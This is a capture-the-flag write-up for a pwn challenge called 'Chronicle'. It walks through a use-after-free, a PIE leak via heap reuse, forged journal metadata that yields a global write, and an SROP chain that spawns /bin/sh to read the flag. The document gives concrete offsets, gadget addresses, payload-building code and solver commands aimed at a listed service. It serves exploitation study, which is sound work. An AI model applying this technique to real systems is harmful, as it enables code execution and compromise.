# Chronicle — Pwn Writeup

| Field | Value |
|---|---|
| Category | Pwn |
| Service | `136.71.32.116:6025` |
| Architecture | Linux x86-64 |
| Runtime | PIE executable with the supplied Scudo allocator/runtime |
| Result | Flag retrieved |

## 1. Challenge overview

Chronicle is an interactive revision-management console. Its commands create, edit, read, and close drafts, and manage a room, journal, and display. The description — “Every draft keeps its past” — hints at stale references to freed objects.

The exploit chain used in this solve was:

1. Demonstrate a Use-After-Free (UAF) read through a closed draft.
2. Reuse the freed draft allocation for a display object and disclose a PIE function pointer.
3. Reclaim a freed journal allocation through the draft table.
4. Forge journal metadata so the `apply` operation writes into `board_state`.
5. Use the display callback and a short SROP chain to execute `/bin/sh`.
6. Read the flag from `/app/flag.txt`.

## 2. Initial binary reconnaissance

The supplied directory contained the challenge executable, a launcher, and the challenge-specific runtime libraries. The launcher sets Scudo options and loads the supplied dynamic loader and libraries.

Useful initial commands were:

```bash
file challenge
nm -n challenge
strings -a challenge
```

The executable was a 64-bit PIE ELF. Its symbol table exposed useful internal functions, including:

| Function | Static offset | Role |
|---|---:|---|
| `draft_create` | `0x1bd0` | Create a draft |
| `draft_shelve` | `0x1cf0` | Close/free a draft |
| `draft_amend` | `0x1d50` | Edit draft contents |
| `draft_read` | `0x1ea0` | Read draft contents |
| `entry_apply` | `0x2080` | Apply uploaded data through journal metadata |
| `display_show` | `0x2180` | Display operation and callback path |
| `dossier_manage` | `0x2420` | Manage the journal |
| `entry_check` | `0x2f20` | Validate journal metadata |
| `vector_call` | `0x30b0` | `pop rax; ret` gadget |
| `terminal_yield` | `0x30c0` | `syscall; ret` gadget |
| `vector_shift` | `0x30d0` | `mov rsp, rdx; ret` gadget |

The launcher’s Scudo configuration was relevant to reproducible local allocator behavior. It was important to run the executable through `run.sh`, rather than launching it with the system runtime accidentally.

## 3. Confirming the UAF read

The ordinary draft path exposed the first vulnerability. Closing a draft freed its data allocation, but the draft entry retained the stale data pointer. The read path accepted the entry even after it was marked inactive.

The test sequence was:

```text
draft add 128
edit 0 0 16
ABCDEFGHIJKLMNOP
read 0 0 16
draft close 0
read 0 0 16
```

The second read still returned `ABCDEFGHIJKLMNOP` after the close operation. This confirmed that the program dereferenced a pointer to freed storage.

A second useful property was the special negative-offset range for inactive drafts. This allowed inspection of memory preceding an allocation. Raw binary output was captured with `script` and inspected using `xxd`:

```bash
script -q -c "./run.sh" /tmp/chronicle.log
xxd -g 1 /tmp/chronicle.log | tail -n 25
```

The terminal’s replacement character (`�`) is not a meaningful decoded value; the hex dump is the reliable representation.

## 4. Leaking PIE through display-object reuse

The display object uses a `0x100`-byte allocation. A draft of the same size class can be freed and its slot reused by the display object.

The relevant sequence is:

```text
draft add 256
draft close 0
display add
read 0 24 8
```

The stale draft pointer now refers to the display allocation. Reading offset `24` (`0x18`) discloses the display’s `render_entry` function pointer.

In the supplied executable, `render_entry` has static offset `0x1210`. Therefore:

```python
pie_base = leaked_render_entry - 0x1210
```

The exploit checks that the resulting base is page-aligned before continuing. The runtime address changes on each new process because of PIE/ASLR.

The `board_state` global is at static offset `0xb000`, so its runtime address is:

```python
board_state = pie_base + 0xb000
```

## 5. Reclaiming the journal allocation

Creating a journal also registers a draft-table entry for the journal allocation. The exploit uses that alias to free the journal’s allocation without using the normal `journal close` path.

The sequence in the solver is:

```text
journal add
draft close 1
draft add 128
```

The newly created 128-byte draft reuses the just-freed journal allocation. The journal’s global reference still points to the same storage, so editing the reclaimed draft changes the metadata subsequently examined by `entry_check()`.

This distinction matters: the exploit uses `draft close` on the journal’s draft alias. The normal journal close path clears the journal’s global state and is not interchangeable with this operation.

## 6. Forging journal metadata

The solver constructs a 128-byte metadata object. The important fields used by the supplied build are:

| Offset | Value | Purpose |
|---|---|---|
| `0x00` | `JRNL\0\0\0\0` | Journal magic |
| `0x10` | `board_state + 0x40` | Destination data pointer |
| `0x18` | `0x400` | Data length |
| `0x20` | `0x800` | Maximum permitted length |
| `0x48` | `0x33` | Validation value |

The equivalent Python construction is:

```python
meta = bytearray(128)
meta[0:8] = b"JRNL\x00\x00\x00\x00"
struct.pack_into("<Q", meta, 0x10, board_state + 0x40)
struct.pack_into("<Q", meta, 0x18, 0x400)
struct.pack_into("<Q", meta, 0x20, 0x800)
struct.pack_into("<Q", meta, 0x48, 0x33)
```

It is written through the reclaimed draft:

```text
edit 2 0 128
```

The solver sends the 128 raw bytes immediately after the command line. The journal checker then sees a structurally valid object whose data pointer targets the global board state.

## 7. Turning `apply` into a controlled write

The solver next prepares a `0x400`-byte payload and invokes:

```text
apply 1024
```

Since `1024 == 0x400`, the requested transfer fits the forged journal length. `entry_apply()` uses the forged pointer and writes the payload into:

```text
board_state + 0x40
```

This converts the metadata forgery into a controlled write over a global structure used by the display path.

## 8. Display callback and SROP

The display path eventually invokes an indirect callback whose state is controlled through `board_state`. The payload uses three executable gadgets:

| Gadget | Runtime address | Instruction |
|---|---|---|
| `vector_shift` | `pie_base + 0x30d0` | `mov rsp, rdx; ret` |
| `vector_call` | `pie_base + 0x30b0` | `pop rax; ret` |
| `terminal_yield` | `pie_base + 0x30c0` | `syscall; ret` |

The initial chain pivots the stack to `board_state + 0x50`, loads syscall number `15` (`rt_sigreturn`) into RAX, and reaches the `syscall` instruction. A 248-byte amd64 signal frame follows the gadget sequence.

The signal frame sets the registers for `execve`:

| Register | Value | Meaning |
|---|---|---|
| RAX | `59` | `execve` syscall number |
| RDI | `board_state + 0x350` | Pointer to `/bin/sh` |
| RSI | `0` | `argv = NULL` |
| RDX | `0` | `envp = NULL` |
| RIP | `pie_base + 0x30c0` | `syscall; ret` gadget |
| RSP | `board_state + 0x3f0` | Controlled stack |

The string `/bin/sh\0` is placed at payload offset `0x310`, which corresponds to `board_state + 0x350` because the `apply` destination starts at `board_state + 0x40`.

The display operation is then triggered with:

```text
show
```

The callback enters the pivot/gadget sequence, `rt_sigreturn` restores the supplied register state, and the next syscall executes `/bin/sh`.

## 9. Flag retrieval

Once the shell is available, the solver sends commands to inspect likely flag locations. During the actual solve, the flag was found at:

```text
/app/flag.txt
```

The command that successfully read it was:

```bash
cat /app/flag.txt
```

The original solver’s initial probes did not include that path, so the command was updated after the path was identified.

## 10. Automation

`chronicle_solve.py` uses only Python’s standard library. It:

1. Connects to the service.
2. Reclaims a display allocation to leak `render_entry`.
3. Calculates the PIE base.
4. Reclaims the journal allocation through its draft alias.
5. Writes forged journal metadata.
6. Applies the SROP payload to `board_state`.
7. Invokes `show` and sends shell commands.

Run it against an active authorized instance with:

```bash
python3 chronicle_solve.py 136.71.32.116 6025
```

The script includes basic prompt handling and error checks. It is tied to the supplied challenge build and its static offsets; a rebuilt binary may require reanalysis.

## 11. Takeaways

- A freed allocation is not automatically safe if stale pointers remain reachable.
- Heap reuse can turn a UAF read into a structured-object disclosure.
- A single function-pointer leak is enough to calculate a PIE base when the static symbol offset is known.
- Aliased object references can make one subsystem’s stale pointer affect another subsystem’s live metadata.
- A validated write primitive can become control-flow hijacking when the destination contains callback state.
- SROP can be useful when a suitable `syscall; ret` sequence and attacker-controlled signal frame are available.

Chronicle combined a UAF, allocator reuse, PIE disclosure, metadata forgery, a global-state write, callback control, and SROP into one exploit chain.
